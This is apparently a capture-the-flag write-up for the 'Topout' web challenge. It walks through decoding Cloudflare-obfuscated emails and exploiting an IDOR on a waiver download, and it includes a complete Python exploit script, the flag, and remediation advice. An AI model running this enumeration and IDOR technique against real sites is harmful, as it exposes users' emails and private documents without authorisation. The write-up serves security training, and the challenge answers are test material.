---
title: "Hack The Holidays CTF 2026: Topout (Web, IDOR)"
description: "Any member's signed waiver, fetched from their base64-encoded email."
date: 2026-12-28 20:40:00 +0000
categories: [Writeups, Hack The Holidays CTF 2026]
hidden: true
tags: [ctf, hacktheholidays, web, idor, broken-access-control, information-disclosure]
---

## Challenge Summary

| Attribute | Details |
|:---|:---|
| **Event** | [Hack The Holidays CTF 2026](https://peshawarpentesters.org/) |
| **Category** | Web / IDOR (base64 email) + Cloudflare email decode |
| **Difficulty** | Medium (100 pts) |
| **Platform** | WebVerse Labs |
| **Flag** | `WEBVERSE{926165b0371259e557871b828b133048}` |
| **Solved By** | **0xR3v3ng3r** |

---

### IDOR on a waiver download, keyed by a base64 email

**Overview.** Topout handles climbing-gym memberships: class booking, plan management, and above all a signed waiver kept on the account. A "signed, per-user document" smells of IDOR: if I can download my waiver, can I download someone else's?

**Reconnaissance.** After sign-up, we examine the waiver download. It goes through:

```
GET /waiver/download?m=<value>
```

where `m` turns out to be the user's email, base64-encoded. For `me@ex.com`, `m = bW9pQGV4LmNvbQ==`. The server does not check that this email matches the current session: just change `m` to download anyone's waiver. This is an IDOR parameterized by an encoded email. We now need an interesting email (staff, founder) whose waiver holds the flag.

**Finding the emails: decoding Cloudflare `data-cfemail`.** The schedule pages `/schedule/101` to `/schedule/105` list class participants with their emails obfuscated by Cloudflare ("email address obfuscation"): instead of the text, there is a `data-cfemail="<hex>"` attribute.

![Cloudflare-obfuscated emails](/assets/img/posts/hack-the-holidays-2026/topout/fig1_cfemail.png){: .shadow .rounded-10 }

This obfuscation is trivial to reverse: the first hex byte is an XOR key, and each following byte is an email character XORed with that key.

```python
def cf_decode(h):
    key = int(h[:2], 16)
    return "".join(chr(int(h[i:i+2],16) ^ key) for i in range(2, len(h), 2))
```

Decoding every `data-cfemail` on the schedule pages yields the participants' emails, including the founder's: `margo@topout.gym` (Marguerite Keller).

**Exploitation: IDOR on the founder's waiver.** We base64-encode the target email and pass it in `m`:

```
margo@topout.gym  ->  base64  ->  bWFyZ29AdG9wb3V0Lmd5bQ==
GET /waiver/download?m=bWFyZ29AdG9wb3V0Lmd5bQ==
```

The server returns her waiver, which contains the flag.

![IDOR waiver -> flag](/assets/img/posts/hack-the-holidays-2026/topout/fig2_flag.png){: .shadow .rounded-10 }

**Flag:** `WEBVERSE{926165b0371259e557871b828b133048}`

### Final exploit (A to Z)

`exploit.py` walks `/schedule/101..105`, decodes every `data-cfemail`, targets the `@topout.gym` email, base64-encodes it and downloads the waiver through the IDOR to extract the flag.

```bash
python exploit.py https://<instance>.mystery-challenges.webverselabs-pro.com
```

{% raw %}
```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
Exploit A-Z - Challenge "Topout" (Hack The Holiday's 2026, MEDIUM, 100 pts)
---------------------------------------------------------------------------
Salle d'escalade. Le telechargement de la decharge (waiver) se fait via
  GET /waiver/download?m=<base64(email)>
sans verifier que l'email est le NOTRE : c'est une IDOR. Les pages de planning
/schedule/101..105 listent les participants avec leurs emails obfusques par
Cloudflare (data-cfemail). En decodant, on trouve l'email de la fondatrice ;
on l'encode en base64 et on telecharge SA decharge -> le flag.

Usage : python exploit.py https://<instance>...
"""
import sys, re, base64, requests

BASE = sys.argv[1].rstrip("/") if len(sys.argv) > 1 else "http://localhost"
S = requests.Session()

def cf_decode(h):
    """Decode un data-cfemail Cloudflare : 1er octet = cle XOR, puis paires hex."""
    key = int(h[:2], 16)
    return "".join(chr(int(h[i:i+2], 16) ^ key) for i in range(2, len(h), 2))

def main():
    emails = set()
    for cls in range(101, 106):
        html = S.get(f"{BASE}/schedule/{cls}", timeout=20).text
        for h in re.findall(r'data-cfemail="([0-9a-f]+)"', html):
            emails.add(cf_decode(h))
    print("[*] emails decodes :", sorted(emails))

    # cible : fondatrice / staff (domaine @topout.gym)
    targets = [e for e in emails if "topout" in e] or list(emails)
    for email in targets:
        m = base64.b64encode(email.encode()).decode()
        r = S.get(f"{BASE}/waiver/download", params={"m": m}, timeout=20)
        f = re.search(r"WEBVERSE\{[^}]+\}", r.text)
        print(f"[*] waiver {email:<22} (m={m}) -> {'FLAG!' if f else r.status_code}")
        if f:
            print("\n[+] FLAG :", f.group(0)); return
    print("[-] flag non trouve")

if __name__ == "__main__":
    main()
```
{% endraw %}

### Analysis

**The attack path, end to end.** The waiver download is parameterized by `?m=<base64(email)>` with no check that the email belongs to the logged-in user: that is the IDOR. To find a target, we read the schedule pages that list participants with Cloudflare-obfuscated emails (`data-cfemail`); that obfuscation decodes with a simple XOR and reveals the founder's email (`margo@topout.gym`). We base64-encode that email, pass it in `m`, and the server serves us the founder's waiver, which holds the flag.

**The logic behind the challenge.** The main vulnerability is an Insecure Direct Object Reference (IDOR, CWE-639): the resource identifier (the encoded email) is guessable/enumerable and the server does not check authorization (the requested `m` must match the session). Base64-encoding the email is not a security measure, it is encoding, not encryption, and gives a false sense of opacity. The second lesson is about `data-cfemail`: many believe it "hides" emails, when it is a reversible anti-scraping obfuscation decoded in one line of code, never a confidentiality protection. The chain thus combines information disclosure (decodable emails) and broken access control (IDOR).

**How to fix it.** The waiver download must be tied to the session: the server should serve only the authenticated user's waiver (ignore any supplied `m`, or verify it matches the current account and that the account is allowed). Better: use an opaque, non-enumerable identifier (a UUID tied to the user) rather than an encoded email. Never confuse encoding (base64) with authorization. On the email-leak side, do not expose personal addresses in accessible pages (even obfuscated): `data-cfemail` is not a protection, so do not publish that data at all to unauthorized visitors.

---

*Challenge solved by **0xR3v3ng3r***
